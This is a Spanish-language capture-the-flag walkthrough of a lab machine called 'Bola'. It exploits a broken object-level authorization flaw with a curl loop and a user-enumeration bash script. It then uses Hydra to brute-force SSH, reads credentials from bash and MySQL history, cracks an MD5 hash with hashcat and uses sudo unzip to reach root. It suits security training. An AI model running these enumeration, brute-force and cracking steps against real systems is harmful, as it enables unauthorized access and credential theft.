# Maquina bola de la plataforma de deckers labs
## Iniciamos el primer escaneo con el comando:
```bash
map -sV -sC 172.17.0.2 
``` 
ejecutando este comando nos dara este resultado:

![alt text](image.png)

tenemos 2 puertos abiertos 

22 de ssh

12345 de werkzeug

vamos a invrstigar el puerto 12345 que seria un framwork de python para realizar aplicaciones web

vamos a correr el siguiente comando para ver que podremos averiguar

````bash
nmap -sV -sC --script vuln 172.17.0.2
````
nos arroja la siguiente informacion 
![alt text](image-4.png)
investigando la version de la aplicacion en la web nos damos cuenta de que al parecer tiene una vulnerabilidad

![alt text](image-1.png)

tambien use el prompt "que vulnerabilidades tiene Werkzeug httpd 2.2.2 (Python 3.11.2)" para ver que respuestas nos daba gemini y esto es lo que nos arrojo 

![alt text](image-2.png)

accedemos al puerto donde corre el framework de la aplicacion "http://172.17.0.2:12345/" y nos encontramos con esto 
![alt text](image-3.png)

vamos a aplicar fuzzing con el siguente comando 
 ````bash
 dirb http://172.17.0.2:12345/
````

y nos arroja lo sigueinte:

![alt text](image-5.png)

````bash
---- Scanning URL: http://172.17.0.2:12345/ ----
+ http://172.17.0.2:12345/console (CODE:400|SIZE:167)                                                        
+ http://172.17.0.2:12345/login (CODE:405|SIZE:153)                                                          
+ http://172.17.0.2:12345/user (CODE:308|SIZE:245) 
````

vamos a invesstigar cada una de esas opciones 

en ste caso el que medio algo iteresante fue "http://172.17.0.2:12345/user"

vamos a aplicar fuzzing a ese endpiont con el siguiente comando

````bash
dirb http://172.17.0.2:12345/user
````

y este fue el resultado 

![alt text](image-6.png)

en todos me da la respuesta de 200 eso quiere decir que tengo acceso a los ID's de los diferentes usuarios del framework

### vulnerailidad BOLA confirmada

usaremos el sigueinte codigo para enumerar la informacion de cada uno de los endspoints 

````bash
for i in $(seq -w 1 20); do
    echo "===== $i ====="
    curl -s http://172.17.0.2:12345/user/$i
    echo
done
````
y el resultado fue este 

````bash
┌──(root㉿kali)-[/home/isai]
└─# for i in $(seq -w 1 20); do
    echo "===== $i ====="
    curl -s http://172.17.0.2:12345/user/$i
    echo   
done
===== 01 =====
{
  "email": "alice@example.com",
  "id": 1,
  "username": "alice"
}

===== 02 =====
{
  "email": "bob@example.com",
  "id": 2,
  "username": "bob"
}

===== 03 =====
{
  "email": "charlie@example.com",
  "id": 3,
  "username": "charlie"
}

===== 04 =====
{
  "email": "diana@example.com",
  "id": 4,
  "username": "diana"
}

===== 05 =====
{
  "email": "edward@example.com",
  "id": 5,
  "username": "edward"
}

===== 06 =====
{
  "email": "fiona@example.com",
  "id": 6,
  "username": "fiona"
}

===== 07 =====
{
  "email": "george@example.com",
  "id": 7,
  "username": "george"
}

===== 08 =====
{
  "email": "hannah@example.com",
  "id": 8,
  "username": "hannah"
}

===== 09 =====
{
  "email": "ian@example.com",
  "id": 9,
  "username": "ian"
}

===== 10 =====
{
  "email": "julia@example.com",
  "id": 10,
  "username": "julia"
}

===== 11 =====
{
  "email": "kevin@example.com",
  "id": 11,
  "username": "kevin"
}

===== 12 =====
{
  "email": "laura@example.com",
  "id": 12,
  "username": "laura"
}

===== 13 =====
{
  "email": "michael@example.com",
  "id": 13,
  "username": "michael"
}

===== 14 =====
{
  "email": "nina@example.com",
  "id": 14,
  "username": "nina"
}

===== 15 =====
{
  "email": "oscar@example.com",
  "id": 15,
  "username": "oscar"
}

===== 16 =====
{
  "email": "paula@example.com",
  "id": 16,
  "username": "paula"
}

===== 17 =====
{
  "email": "quinn@example.com",
  "id": 17,
  "username": "quinn"
}

===== 18 =====
{
  "email": "rachel@example.com",
  "id": 18,
  "username": "rachel"
}

===== 19 =====
{
  "email": "steven@example.com",
  "id": 19,
  "username": "steven"
}

===== 20 =====
{
  "email": "tina@example.com",
  "id": 20,
  "username": "tina"
}

                                                                                                                    
┌──(root㉿kali)-[/home/isai]
└─# 

````

me da una lista de usuarios, podria extraer los nombres de los usuarios para saber cual tiene acceso a ssh hare un codigo en bash para extraer usuarios:

primero se instalan las dependencias correspondientes 

````bash
sudo apt install jq -y 

````

en mi caso yo le llame al codigo escaner.sh y usando el comando 

````bash
nano escaner.sh

````

el codigo es el siguiente 

````bash


#!/bin/bash

URL="http://172.17.0.2:12345/user"
ARCHIVO="usuarios.txt"

# Limpiar archivo anterior
> "$ARCHIVO"

for i in $(seq 1 20); do

    respuesta=$(curl -s "$URL/$i")

    usuario=$(echo "$respuesta" | jq -r '.username // empty')

    if [ -n "$usuario" ]; then
        echo "$usuario" >> "$ARCHIVO"
        echo "[+] Usuario encontrado: $usuario"
    fi

done

echo
echo "[+] Extracción terminada."
echo "[+] Resultados guardados en $ARCHIVO"
 ````

 el codigo enumerara todos los usuarios que encuentre dentro de las peticiones y los guardara en un archivo .txt que se llamara "usuarios.txt"

 damos permisos de ejecucion con 

 ````bash

 chmod +x scaner.sh
 ````
 y corremos el codigo con 

 ````bash
 ./scaner.sh
 ````
 y los resultados son los siguientes:

 ![alt text](image-7.png)

intentaremos un ataque con hydra para verificar cual es el usuario que tiene acceso a ssh usando la lista que nos proporcino el codigo de bash

````bash
hydra -L usuarios.txt -P /usr/share/wordlists/rockyou.txt ssh://172.17.0.2
````

obtuvimos este resultado

![alt text](image-8.png)

vamos a comprobar si tenemos acceso a ssh por los nombres encotrados 

![alt text](image-9.png)

y efectivamente tenemos acceso al servidor 

explorado el servidor nos encontramos con esto que al parecer es un historial por mysql
![alt text](image-10.png)

aun asi ñp mas interesante es que hay un archivo .zip en la raiz del sistema 
![alt text](image-11.png)

aqui el archivo secretitosecretazo.zip no se puede descargar ni leer ya que tiene esta protegido solo por root
![alt text](image-12.png)

vamos a revisar los historiales de mysql y bash con  los siguientes comandos 

````bash
cat ~/.bash_history
````

````bash
cat ~/.mysql_history 
````
y nos arroja resultados interesantes con respecto a las bases de datos 

![alt text](image-13.png)

aplicaremos el siguiente coando para entrar a las bases de datos 

````bash
mysql -u steven -psteven
````
nos arroja ls siguiente informacio 
![alt text](image-14.png)

usando el comando 

````bash
DESCRIBE usuarios;
`````
podemos ver que hay tablas de contraseñas 

![alt text](image-15.png)

vamos a seguir explorando las bases de datos ya que se encontraron pistas de credenciales ofuscadas y aplicando los siguientes comandos encontramos una tabla interesante 

````bash
mysql -u steven -psteven
````
seguido de 

````bash
USE secretido;
````
y aplicamos el siguiente comando para seleccionar los usuarios y las contraseñas que al parecer tienen un hash

````bash
SELECT id, usuario, password FROM usuarios;
````
y nos arroja una tabla muy interesante

![alt text](image-16.png)

vamos a revisar la contraseña de baluadmin por que es un usuario valido dentro del servidor, para lograrlo usaremos hashcat y la forma es la siguiente 

usaremos primero este comando para guardaremos el hasho en un archivo compatible usando este comando 

````bash
echo 'aa87ddc5b4c24406d26ddad771ef44b0' > baluadmin.hash
````
una vez guardado ese nombre usaremos hashcat para que nos de informacion al respecto 
````bash
echo 'aa87ddc5b4c24406d26ddad771ef44b0' > baluadmin.hash
````
![alt text](image-17.png)

nos dice que es es un formato MD%
vamos a aplicar este comando para que calcule la contraseña 

````bash
hashcat -m 0 -a 0 baluadmin.hash /usr/share/wordlists/rockyou.txt
````
el resultado seria el siguiente

![alt text](image-18.png)

![alt text](image-19.png)

y cuando termie usaremos este codigo para que nos enseñe el resultado 

````bash
hashcat -m 0 baluadmin.hash --show
````

![alt text](image-20.png)

la contrasela del usuario baluadmin es estrella
vamos a comprovarlo

efectivamoente es la contraseña del usuario ahora si podemos ver el documento .zip

y cono podemos ver son el comando 

````bash
sudo -l 
````
podemos abrir el archivo .zip ya que unzip tiene privilegios de sudo para ese usuario

![alt text](image-21.png)

descomprimimos el archivo y encontramos la contraseña de root 

![alt text](image-22.png)

ejecutando la contraseña de root efectimamente tenemos el root del sistema

![alt text](image-23.png)